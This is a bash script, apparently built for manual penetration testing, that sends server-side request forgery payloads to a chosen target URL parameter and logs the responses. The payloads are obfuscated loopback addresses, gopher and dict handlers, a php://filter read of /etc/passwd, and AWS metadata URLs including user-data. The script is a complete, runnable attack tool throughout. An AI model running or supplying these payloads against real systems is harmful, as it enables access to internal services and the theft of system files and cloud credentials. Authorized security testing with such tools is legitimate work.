#!/bin/bash
#
# manual_ssrf_test.sh
#
# Manual SSRF Testing - 100% Manual, No Scanners
# Tests alternative IP formats and exotic handlers using curl
#
# Usage:
#   ./manual_ssrf_test.sh <BASE_URL> <endpoint> <param>
#   ./manual_ssrf_test.sh http://target.com /api/fetch url
#
# Compliance: Manual testing only - uses curl, no automated scanners

set -e

BASE_URL="$1"
ENDPOINT="$2"
PARAM="$3"
EMAIL="${EMAIL:-test@example.com}"

if [ -z "$BASE_URL" ] || [ -z "$ENDPOINT" ] || [ -z "$PARAM" ]; then
    echo "Usage: $0 <BASE_URL> <endpoint> <param>"
    echo "Example: $0 http://target.com /api/fetch url"
    exit 1
fi

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
RESULTS_DIR="advanced_ssrf_results_${TIMESTAMP}"
mkdir -p "$RESULTS_DIR"

echo "============================================================"
echo "Manual Advanced SSRF Testing"
echo "============================================================"
echo "Target: $BASE_URL"
echo "Endpoint: $ENDPOINT"
echo "Parameter: $PARAM"
echo ""
echo "[*] MANUAL TESTING - No automated scanners"
echo "    Using curl with handcrafted payloads"
echo ""

# Alternative IP formats
echo "[*] Testing alternative IP representations..."
IP_FORMATS=(
    "http://0177.1/"
    "http://0x7f.1/"
    "http://127.000.000.1/"
    "http://2130706433/"
    "http://[::1]/"
)

for ip in "${IP_FORMATS[@]}"; do
    encoded=$(printf '%s' "$ip" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: $ip"
    start=$(date +%s)
    curl -k -s -w "\nHTTP_CODE:%{http_code}\nTIME:%{time_total}\n" \
        -H "User-Agent: ManualSSRFTest/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        --max-time 10 \
        "$url" > "${RESULTS_DIR}/ip_$(date +%s).txt" 2>&1 || true
    end=$(date +%s)
    elapsed=$((end - start))
    
    if [ $elapsed -gt 2 ]; then
        echo "    [*] Slow response ($elapsed seconds) - potential SSRF"
    fi
    sleep 1
done

# Exotic handlers
echo ""
echo "[*] Testing exotic protocol handlers..."
EXOTIC_HANDLERS=(
    "gopher://127.0.0.1:80/"
    "dict://127.0.0.1:80/"
    "php://filter/read=string.rot13/resource=file:///etc/passwd"
)

for handler in "${EXOTIC_HANDLERS[@]}"; do
    encoded=$(printf '%s' "$handler" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: ${handler:0:50}..."
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualSSRFTest/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        --max-time 10 \
        "$url" > "${RESULTS_DIR}/exotic_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# AWS metadata endpoints
echo ""
echo "[*] Testing AWS EC2 metadata endpoints..."
AWS_ENDPOINTS=(
    "http://169.254.169.254/latest/meta-data/"
    "http://169.254.169.254/latest/meta-data/local-hostname"
    "http://169.254.169.254/latest/user-data"
)

for aws_url in "${AWS_ENDPOINTS[@]}"; do
    encoded=$(printf '%s' "$aws_url" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: $aws_url"
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualSSRFTest/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        --max-time 10 \
        "$url" > "${RESULTS_DIR}/aws_$(date +%s).txt" 2>&1 || true
    sleep 1
done

echo ""
echo "[*] Manual testing complete"
echo "[*] Results saved to: $RESULTS_DIR"
echo ""
echo "Next steps:"
echo "  1. Manually review each response file"
echo "  2. Check for connection errors (indicates SSRF attempt)"
echo "  3. Check response times (delays indicate network requests)"
echo "  4. Document findings manually"



